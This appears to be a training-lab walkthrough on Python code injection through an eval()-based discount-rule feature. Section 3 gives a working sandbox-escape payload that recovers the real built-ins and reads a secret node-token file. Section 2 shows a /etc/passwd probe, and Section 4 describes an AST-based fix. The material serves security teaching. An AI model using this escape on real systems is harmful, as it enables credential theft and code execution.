# Walkthrough: Discount rules (CI-01)

**Environment:** CPython 3.12 `eval()` (worker `rules-pricing`) · **Account:** `marcus.lindqvist`

This is general code injection, not template injection: the formula is executed as Python code.

## 1. Find the feature

Sign in as `marcus.lindqvist` and open **Pricing → Discount rules → 1**. A rule is a formula evaluated
against a quote, and **Test** runs it against a sample quote (subtotal 18,450, quantity 60, Gold customer
in EMEA for 7 years). Legitimate formulas:

```
subtotal * 0.05 if customer.segment == 'Gold' else 0
```

→ `922.5`

```
min(subtotal * 0.08, 2500) if quantity >= 50 else 0
```

→ `1476.0`

## 2. Fingerprint the evaluator

Python syntax works (conditional expressions, `min`, `round`), and errors read like Python's:
`subtotal *` gives *"Rule error: invalid syntax (line 1)"*. Built-ins are missing:
`open('/etc/passwd')` gives *"Rule error: NameError: name 'open' is not defined"*. The rule runs through
`eval()` with an emptied `__builtins__`.

## 3. Walk the object graph

Every object knows its class. The empty tuple leads to `object`, and `object.__subclasses__()` lists
every class loaded in the process. `warnings.catch_warnings` is always loaded; an instance's `_module`
attribute is the `warnings` module, whose `__builtins__` is the real built-ins dictionary:

```
[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()._module.__builtins__['open']('/srv/worker/secrets/node-token').read()
```

The test answers *"Rule returned a non-numeric value: '…'"* with the 32-character node token, and the
lab is solved. This payload was tested against CPython 3.12.

## 4. The fix

Switch to the patched build and test the same formula: *"The rule is not valid: unsupported expression."*
`secure_test()` parses the formula with `ast.parse(mode="eval")` and interprets the tree itself. Only
numbers, strings, the fields `subtotal`, `quantity`, `customer.segment`, `customer.region` and
`customer.years`, arithmetic, comparisons, `and` / `or` / `not`, conditional expressions and calls to
`min`, `max`, `round` and `abs` exist in that language. The legitimate formulas above give the same
results in both builds.
